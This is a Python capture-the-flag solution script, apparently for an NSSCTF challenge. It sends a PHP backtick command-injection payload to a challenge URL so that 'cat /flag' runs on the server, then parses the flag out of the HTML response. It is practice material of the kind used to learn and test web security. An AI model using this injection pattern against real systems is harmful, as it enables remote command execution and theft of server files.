import requests

url = "http://node5.anna.nssctf.cn:27183/F1l1l1l1l1lag.php"
r = requests.get(url, params={
    'get': '`$_GET[1]`;',
    '1': 'cat /flag'
})

# 提取命令执行结果（在 </code> 之后）
if '</code>' in r.text:
    result = r.text.split('</code>')[-1]
    # 移除 HTML 实体和标签
    import re
    result = re.sub(r'<[^>]+>', '', result)
    result = re.sub(r'&[a-z]+;', ' ', result)
    print("="*50)
    print("FLAG:")
    print("="*50)
    print(result.strip())
else:
    print(r.text[-2000:])